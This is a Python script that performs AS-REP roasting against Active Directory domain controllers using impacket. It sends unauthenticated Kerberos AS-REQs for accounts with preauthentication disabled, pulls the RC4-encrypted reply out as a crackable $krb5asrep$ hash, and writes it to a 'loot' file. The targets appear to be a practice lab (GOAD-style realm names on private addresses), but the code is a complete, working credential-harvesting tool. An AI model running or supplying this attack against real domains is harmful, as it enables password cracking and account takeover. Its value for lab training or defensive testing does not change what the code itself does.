#!/usr/bin/env python3
"""AS-REP probe for known DONT_REQ_PREAUTH users, capture both AS-REP and KRB-ERROR."""
import os, sys, struct, datetime, json
from impacket.krb5 import constants
from impacket.krb5.types import Principal, KerberosTime
from impacket.krb5.asn1 import AS_REQ, AS_REP, KRB_ERROR, KDCOptions, seq_set
from pyasn1.codec.der import encoder, decoder
import socket

PROBES = [
    # (user, realm, dc)
    ('brandon.stark', 'NORTH.SEVENKINGDOMS.LOCAL', '192.168.56.11'),
    ('missandei',     'ESSOS.LOCAL',              '192.168.56.12'),
    # also try an obviously-non-DONT_REQ_PREAUTH user for negative control
    ('Administrator', 'NORTH.SEVENKINGDOMS.LOCAL', '192.168.56.11'),
    ('vagrant',       'SEVENKINGDOMS.LOCAL',      '192.168.56.10'),
]

def kdc_xact(dc_ip, data, port=88, timeout=8):
    s = socket.socket()
    s.settimeout(timeout)
    s.connect((dc_ip, port))
    s.sendall(struct.pack('>I', len(data)) + data)
    hdr = b''
    while len(hdr) < 4:
        chunk = s.recv(4 - len(hdr))
        if not chunk: break
        hdr += chunk
    if len(hdr) < 4:
        s.close()
        return None
    ln = struct.unpack('>I', hdr)[0]
    buf = b''
    while len(buf) < ln:
        chunk = s.recv(ln - len(buf))
        if not chunk: break
        buf += chunk
    s.close()
    return buf

def build_asreq(user, realm):
    asreq = AS_REQ()
    asreq['pvno'] = 5
    asreq['msg-type'] = 10
    body = asreq['req-body']
    kdcopt = KDCOptions()
    kdcopt['forwardable'] = 1
    kdcopt['renewable'] = 1
    kdcopt['renewable-ok'] = 1
    body['kdc-options'] = kdcopt
    body['cname'] = Principal(user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    body['realm'] = realm
    body['sname'] = Principal('krbtgt', realm, type=constants.PrincipalNameType.NT_SRV_INST.value)
    body['till'] = KerberosTime.asn1(datetime.datetime.utcnow() + datetime.timedelta(days=1))
    body['rtime'] = KerberosTime.asn1(datetime.datetime.utcnow() + datetime.timedelta(days=1))
    body['nonce'] = struct.unpack('Q', os.urandom(8))[0]
    seq_set(body, 'etype', [23, 17, 18])
    return encoder.encode(asreq)

for user, realm, dc in PROBES:
    print(f'\n=== probe {user}@{realm} @ {dc} ===', flush=True)
    try:
        blob = build_asreq(user, realm)
        print(f'  AS-REQ built: {len(blob)} bytes', flush=True)
        resp = kdc_xact(dc, blob)
        if resp is None:
            print('  no response', flush=True)
            continue
        print(f'  raw response: {len(resp)} bytes, first 16 hex: {resp[:16].hex()}', flush=True)
        # try AS-REP first
        try:
            asrep, _ = decoder.decode(resp, asn1Spec=AS_REP())
            print('  decoded as AS-REP', flush=True)
            cname = str(asrep['cname']) if 'cname' in asrep else '?'
            crealm = str(asrep['crealm']) if 'crealm' in asrep else '?'
            print(f'    cname={cname} crealm={crealm}', flush=True)
            try:
                etype = int(asrep['enc-part']['etype'])
                cipher = bytes(asrep['enc-part']['cipher'])
                print(f'    etype={etype} cipher_len={len(cipher)}', flush=True)
                if etype == 23 and len(cipher) > 0:
                    line = f'$krb5asrep$23${cname}@{crealm}:{cipher.hex()}\n'
                    print(f'  >>> HASH: {line.strip()}', flush=True)
                    with open('/tmp/loot/asrep_probes.txt', 'a') as f:
                        f.write(line)
            except Exception as e:
                print(f'    enc-part parse fail: {e}', flush=True)
        except Exception:
            print('  not AS-REP, try KRB-ERROR', flush=True)
        try:
            err, _ = decoder.decode(resp, asn1Spec=KRB_ERROR())
            ecode = int(err['error-code'])
            etext = str(err['e-text']) if 'e-text' in err and err['e-text'] is not None else ''
            edata = bytes(err['e-data']) if 'e-data' in err and err['e-data'] is not None else b''
            print(f'  KRB-ERROR code={ecode} text={etext!r} edata={edata.hex()[:64] if edata else ""}', flush=True)
        except Exception as e:
            print(f'  not KRB-ERROR either: {e}', flush=True)
            print(f'  raw response hex (first 100): {resp[:100].hex()}', flush=True)
    except Exception as e:
        print(f'  ERR: {type(e).__name__}: {e}', flush=True)
